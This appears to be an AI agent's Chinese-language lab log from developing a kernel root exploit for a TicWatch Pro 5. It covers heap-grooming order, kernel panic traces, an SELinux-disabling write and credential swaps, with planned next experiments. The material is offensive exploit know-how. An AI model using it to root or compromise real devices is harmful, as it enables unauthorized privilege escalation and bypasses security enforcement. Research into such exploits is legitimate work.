# Round 71 — AFU 复测（第一次真正在 AFU 上打）+ 上游对照

日期：2026-10-01 01:22–01:55　设备：TicWatch Pro 5 / dace / 5.15.144-android13-8-gc8ae98590581-ab151

用户指出前几轮的「AFU 检查」其实一直是 BFU，因为我没有让设备解锁。这一轮把它纠正了。

---

## 1. 本轮确实是在 AFU 上打的（先把状态钉死）

用五个独立信号确认，不是靠 `dstate` 一个：

```
ce_available=true
crypto.state=encrypted       ro.crypto.type=file      (FBE)
dumpsys user -> State: RUNNING_UNLOCKED ; Started users state: [0=RUNNING_UNLOCKED]
/data/user/0 与 /data/user_de/0 均存在，CE 目录 142 项
mWakefulness=Dozing          (解锁后屏幕灭，属正常)
```

## 2. AFU 实测结果：**第一次 walk 就崩**（与用户描述一致）

```
[*] [spray] mm_struct leaked=0xffffff805df3c000 +1950ms
[*] [spray] leaked=ffffff805df3c000 slab_base=ffffff805df3c000 frag_order=2
[*]   pi_tree = {pc=ffffff805df3c100 right=0 left=ffffff8002d240f8} -> 0x...7c4 *(target)=value  [upstream shape]
[*]   store bytes: 00 c1 f3 (enforcing/checkreqprot/initialized)
[*] [slab] target window: mm 784->768 (-16) slabs 49->48 (-1) act 737->736 -> target slab discarded
[*] [slab] whole prepare: mm 800->768 (-32) slabs 50->48 (-2)
[*] [spray] reclaim: pairs=48 used=48 queued_frag_pages=1248 attempts=48 last_errno=0
[*] prepare_kernel_page ok attempt=1 +2255ms
[*] mcast route enter ... page=ffffff805df3c000 lock=ffffff805df3ce80
[*] mcast route seq=1 prev_ret=0 prev_errno=0 calls=0 success=0
        <-- 内核 panic，设备自行重启
```

pstore（`pstore/afu2_dmesg-ramoops-0.txt`）：

```
[  154.633801] Unable to handle kernel read from unreadable memory at virtual address 0000007fd6a87028
[  154.633934] Internal error: Oops: 0000000096000005 [#1] PREEMPT SMP
[  154.634730] CPU: 2 PID: 10297 Comm: gl122
[  154.634752] pc : rt_mutex_adjust_prio_chain+0x4b8/0x14c0
```

故障地址是**用户栈地址**（`0x7f…`），说明 walk 读到的 `rb_leftmost` 还是
`mm_struct.saved_auxv[]` 的内容 ⇒ **那块页从来不是我们的**。

### 结论：几何全对，坏的只有「页归属」

| 环节 | AFU 实测 |
|---|---|
| `direct map` 边界 | `dram=1774 MB -> end=ffffff80ddcc8000` ✓（gl122 收紧生效）|
| 目标 slab 被 discard | ✓ `slabs 49->48`、`act 737->736`（该 slab 只有 1 个活对象）|
| reclaim | `pairs=48 queued_frag_pages=1248` ✓ |
| `prepare_kernel_page` | `ok attempt=1` ✓ |
| **页归属** | ✗ 页仍是 mm_struct 残骸 → walk panic |

`prepare_kernel_page ok` 只检查 `fake_right` 第 3 字节非 0（防 `selinux_state.initialized` 被写 0），
**它不验证 reclaim 是否真的拿回了 `base` 那块页**——这是整条链路里唯一没有证人的地方。

---

## 3. 根因：端口自己加的 presteal 落在**上游什么都没放**的那个槽位里

上游 `support/util.cpp` 的 `prepare_kernel_page()` 顺序（逐行对照）：

```
sendmsg(pcp_shaping_sv[0], &msg, 0);        // 先占一个 frag 块
pin_to_core(main_cpu); sched_yield x4
close(pre_ctx.memfds[i]);                    // 批量释放 slab
close(post_ctx.memfds[i])  (除最后一个)
close(spray_ctx.memfds[i] step objs_per_slab)
close(pcp_shaping_sv[0]); close(pcp_shaping_sv[1]);   // 释放那个 frag 块
sched_yield x4
close(leak_fd);                              // 目标 slab free —— 紧接 shaping free
for (i < SKB_RECLAIM_SENDS=4) sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT);
```

关键：**shaping free 与目标 free 之间上游没有别的东西**，所以目标块正好压在
PCP LIFO 顶端，接下来的 4 次 `sendmsg` 直接拿走它。上游的 reclaim 因此小得惊人——
**一个 socketpair、4 次 sendmsg**，`MM_ORDER=3`（32 KB slab）、`SKB_SEND_SIZE=65536`。

而我的端口在这两者之间插了：

```c
if (use_presteal && !presteal_hold_through) presteal_released = presteal_pool(0, &pk_iov);
SYSCHK(close(memfd_leak));
```

`presteal_pool(0)` **一次释放 ~1040 个 order-2 块**，正好砸在 shaping free 和目标 free 之间，
把上游赖以成立的 LIFO 顺序冲掉。端口自己的注释也承认这个失败模式：

> *"the target slab's 4 pages, when finally discarded, land on the **MOVABLE pcp list**.
> No UNMOVABLE skb frag allocation ever pops that list — which is exactly the failure observed:
> discard_slab ran (num_objs -16, nr_slabs -1) but the payload page never appeared at `base`."*
>
> *"A block parked on a mismatched pcp pindex is unreachable by any amount of extra allocation,
> which is why widening SKB_RECLAIM_PAIRS alone was never going to fix this."*

也就是说：**加大 reclaim 广度不是解法**（这一条省掉了一个无意义的实验），
真正的杠杆是"目标块最后落到哪个 pcp 链表"，而那取决于 free 的顺序与
目标页所在 pageblock 的 migratetype —— 后者在 AFU 会被背景活动改变，在 BFU 不会。
在解锁的手表上（499 进程、churn 实测 **~6.4k pages/s**）1040 块的"抽干"根本压不住背景补充。

---

## 4. BFU 上做的对照实验（免费、可重复）

| 配置 | 结果 | 说明 |
|---|---|---|
| `PRESTEAL=1 FLUSH=1`（当前默认） | **ROOT**（多次，含 3 次 walk 全 `won seq=1`） | BFU 默认可用 |
| `PRESTEAL=0 FLUSH=1` | ROOT（历史 trial_new2 亦同） | presteal 并非必需 |
| `PRESTEAL=0 FLUSH=0`（≈纯上游形态） | **panic** | 复现；pre-close flush 在**本端口**是承重的 |
| `PRESTEAL_HOLD=1`（保持抽干不放） | **失败**（`rootprocs=0`） | 与注释预言一致：目标块留在错配 pcp 链表上 |
| BFU + 自己造的 mm_struct churn（fork 环，**15 337–31 368 pages/s**、457 进程） | W1/W2 两次 `route won` 后 panic | 在 BFU 复现了"churn 下崩"，代价为零 |

⇒ 在 BFU 上，本端口需要 `FLUSH=1`；`PRESTEAL` 不是必需项。

---

## 5. 由此得到的 AFU 候选（下一轮的实验）

**`GHOSTLOCK_FLUSH=1 GHOSTLOCK_PRESTEAL=0`** —— 保留本端口承重的 pre-close flush，
把落在"上游什么都没放"那个槽位里的 1040 块 burst 去掉。BFU 证据（trial_new2）表明
`PRESTEAL=0` 不会破坏功能，而它正是本轮定位到的 AFU 头号嫌疑。

备选（若上一个仍崩）：
1. 把 `pcp_shaping` 的 send/close 与 `close(memfd_leak)` 之间的**一切**都去掉
   （现在中间还隔着 `mm_slab_probe()`、`diag_snap("F5 …")` 和两条注释里的诊断——它们在
   `g_diag` 下才读 /proc，但 `mm_probe5` 是**无条件**跑的，即窗口里有两次 seq_file kvmalloc）。
2. 对齐上游的 reclaim 规模（`PAIRS=1 SENDS=4`）——只有在页真的落在 LIFO 顶端时才有意义，
   所以必须先做 1 与上面的主实验。

---

## 6. 本轮顺带修掉的环境问题（都已验证）

1. **`unlabeled` 残留清理完毕**：`/data/local/tmp` 的 `grep -c unlabeled` 现在为 **0**。
   机制：这些 inode 是在 `selinux_state.initialized==0` 的窗口里创建的，**就地覆盖不会改标签**
   （payload 的 `O_CREAT|O_TRUNC` 发布正是就地覆盖），所以只有 `restorecon` 能修。
   注意 toybox 的坑：`restorecon -R /data/local/tmp` 会打印
   `Skipping restorecon on directory(/data/local/tmp)` 然后**什么都不做**，必须逐文件调用。
2. **修标签的正确通道 = 根 hook**：payload 会执行
   `/data/local/tmp/glroot.hook.sh`（以 uid 0）。已放好一次性 hook（跑完自删），
   下一次成功注入即自动把标签修干净。这也解释了之前"root 探针偶发假阴性"：
   当 `su` 是 `unlabeled` 时 shell 无法 exec 它，`su -c 'echo ROOT-OK'` 会失败，而设备其实已 root。
3. **注入脚本要带 `GHOSTLOCK_FORCE_W1=1`**：上一轮成功后设备停留在 permissive，
   再跑一次就会走 "SELinux already permissive" 短路 → 单跑 W2 → 必然 panic。
   加上 FORCE_W1 后脚本在**任何**启动状态下都有效（本轮因此少浪费两次重启）。
4. **`adb reboot` 在部分状态下是空操作**（返回成功、uptime 继续涨）；
   需要 root 时用 `echo b > /proc/sysrq-trigger`。本轮两种情形都遇到过。
5. 混淆变量排除：`state=[ State: RUNNING_LOCKED]` 之后**不要**相信上一次 run 留下的
   root 进程——`rootprocs`/`su -c` 会被旧监听器骗成"成功"。本轮就出现过一次假阳性。

---

## 7. 现在设备的状态

```
BFU / RUNNING_LOCKED / enforce=1 / bootid=c36ee198
/data/local/tmp: gl112..gl122、chain5.sh、glroot.hook.sh(已就位)、unlabeled=0
```

**下一步需要用户解锁一次**，然后跑 `FHUSH=1 PRESTEAL=0` 的完整链；
若崩，设备自动回 BFU，再用备选 1 继续。

---

## 8. 追加（01:57–02:15）：两个候选都被否掉，AFU 仍坏

用户描述正确：前几轮的 AFU 其实是 BFU。这轮第一次真的在 AFU 上打，并做了两次修复尝试。

### 8.1 实验记录

| # | 环境 | 配置 | 结果 |
|---|---|---|---|
| 1 | **AFU**（`RUNNING_UNLOCKED`/`ce_available=true`/`crypto.type=file`，boot `d0fca42d`）| gl122 `FLUSH=1 PRESTEAL=1`（默认）| discard ✓ / reclaim 1248 ✓ / prepare ok ✓ → **第一次 walk panic** |
| 2 | BFU | gl122 `FLUSH=1 PRESTEAL=0` | **ROOT**（3 次 walk 全 `won seq=1`、`pool(held=0)`）—— 候选在 BFU 有效 |
| 3 | **AFU** | gl122 `FLUSH=1 PRESTEAL=0` | **仍然第一次 walk panic**（`churn 2297 pages/s`）⇒ **去掉 presteal 不是解** |
| 4 | BFU | gl122 `FLUSH=0 PRESTEAL=0` | panic（重复验证：pre-close flush 在 BFU 是承重的）|
| 5 | BFU | **gl123** `FLUSH=0 PRESTEAL=0`（把 `/proc/slabinfo` 读移出 shaping-free→目标-free 窗口）| **仍然 panic** ⇒ 那个窗口里的 /proc 读也不是元凶 |

### 8.2 因此可以排除的三条

1. **不是 reclaim 广度**（端口注释早就写过，本轮直接验证）。
2. **不是 presteal burst**（AFU 去掉后照崩）。
3. **不是窗口里的 /proc 读**（移出后 `FLUSH=0` 照崩）。

### 8.3 剩下的结构性问题

端口与上游在 `prepare_kernel_page()` 上已经**积累了三处上游没有的机制**：
`presteal_pool()`（1040 块 burst）、`flush_pcp_burst()` 的两处 burst、
以及多槽路由所需的额外状态。目前只验证了"BFU 需要 `FLUSH` bit0"，
但**没有验证每一处机制在本内核上是否真的有据**（它们大多是历史上为了绕开某个症状加的）。

**下一步应当是"重写对齐"而不是继续调参**：照上游 `support/util.cpp` 的
`prepare_kernel_page()` 逐行重写这一段的顺序（shaping send → pin → 批量 close memfd →
close shaping → yield → close(leak_fd) → reclaim），把三处额外机制**逐项做成可开关**并在
BFU 的 churn 试验台上重测。只有把"哪些机制真有必要"这件事测清楚，AFU 才可能稳态。

### 8.4 顺带：用户报的"按任意按钮无反应"

解锁后 `MemFree` 只有 **17 MB**（`MemAvailable` 568 MB、swap 1.2 GB 空闲），
`am kill-all` 后立刻回到 319 MB。低内存 + LMK 抖动很可能就是界面无响应的直接原因；
它与本次 exploit 的关系（是否由 W1 的 `selinux_state` 写入或 W2 的 cred 交换间接引起）
尚未查明，用户要求稍后处理，记在此处。

---

## 9. 追加（02:32–02:50）：把「干扰」假设**证伪**了 —— 设备安静如 BFU，AFU 照样首步崩

用户（正确）指出我在 oracle 上跑偏，让我回到链路上：**"顺着触发链路往下走使其稳定，以及解锁后仍稳定"**。
于是用一次解锁做了最直接的实验：**把 AFU 与 BFU 之间唯一测得到的差别拿掉，再打。**

### 9.1 静音过程（root，AFU）

```
清前：wifi_on=1  bt_on=1  procs=429  MemFree=18 MB      <- 只有 18 MB！这也解释了"界面按不动"
svc wifi disable / svc bluetooth disable / am kill-all   -> 几乎无效（procs=431, MemFree=21 MB）
sync; echo 3 > /proc/sys/vm/drop_caches                   -> MemFree=164 MB  ✓（强杠杆）
```

### 9.2 打链（`FLUSH=1 PRESTEAL=0`，BFU 已验证的配置）

同一次启动的日志：

```
[*] [settle] churn metric = psi-full-stall-us/s
[*] [churn] 0 psi-full-stall-us/s memfree=119680 kB memavail=559828 kB
        <- PSI 内存 stall = 0：机器处于**完全安静**状态
[*] [spray] reclaim: pairs=48 used=48 queued_frag_pages=1248 ... pool(held=0 rel_pairs=0)
[*] prepare_kernel_page ok attempt=1 +2145ms
[*] mcast route enter ... page=ffffff805f454000 lock=ffffff805f454e80
[*] mcast route seq=1            -> 内核 panic，设备重启回 BFU
```

### 9.3 结论：**"AFU 是因为忙/干扰"被证伪**

- PSI stall = 0（exploit 自己的度量，且这次能读到 PSI，说明是 permissive 下的真空闲态）；
- run 期间 MemFree 119 MB（对比 BFU 的 250–320 MB，已经同一量级）；
- 射频关闭、后台清过。

**仍然死在第一步 walk。** 于是可以排除：后台 churn、内存压力、射频/软中断干扰。
⇒ AFU 的差异是**结构性的**，不是负载性的。

### 9.4 收窄后的结构假设（与端口自己的注释一致）

AFU 有 **~430 个进程**，BFU 只有个位数 ⇒ mm_struct 缓存的 slab 数量差一到两个数量级。
后果：目标 slab 所在 **pageblock 的 migratetype** 更可能是 `MIGRATE_MOVABLE`
（被某次 slab 分配通过 fallback 偷走、但还没被 `move_freepages_block()` 重新标记）。
一旦如此，目标 slab 被 discard 后那 4 页会落到 **MOVABLE 的 pcp 链表**上，
而我们的 reclaim 用的是 **UNMOVABLE 的 skb frag** —— 端口注释里写的就是这句话：

> *"the target slab's 4 pages … land on the MIGRATE_MOVABLE pcp list. No UNMOVABLE skb
> frag allocation ever pops that list."*

### 9.5 由此暴露的一个**结构性不对称**（下一步的关键）

用户态能造出的 order-2 **page allocator** 分配里，skb frag 是 UNMOVABLE；
而 anon/页缓存是 MOVABLE，但用户态只能以 **order-0** 触发（THP 是 order-9）——
**拿不到"MOVABLE 且 order-2、又能把 payload 写进去"的分配**。
所以如果目标真的park 在 MOVABLE 链表上，现有的 reclaim（无论多宽）都取不到它，
唯一出路是**先把那块 pageblock 变成 UNMOVABLE** —— 而这正是 D1 想干的事，
只是 D1 的做法（释放 burst 之前先 drain）在 AFU 被 430 个进程的稳态分配抵消了。

**候选实验（下一次解锁）**：在 AFU 上试 `GHOSTLOCK_PRESTEAL_HOLD=1`
（把 drain 保持整个窗口，逼 spray 走 fallback 并重标 pageblock）——
它在 BFU 上失败过（因为少了把目标推去 buddy 的 burst），但 AFU 的 PCP 形态与 BFU 不同，
这个组合**在 AFU 上从未测过**。
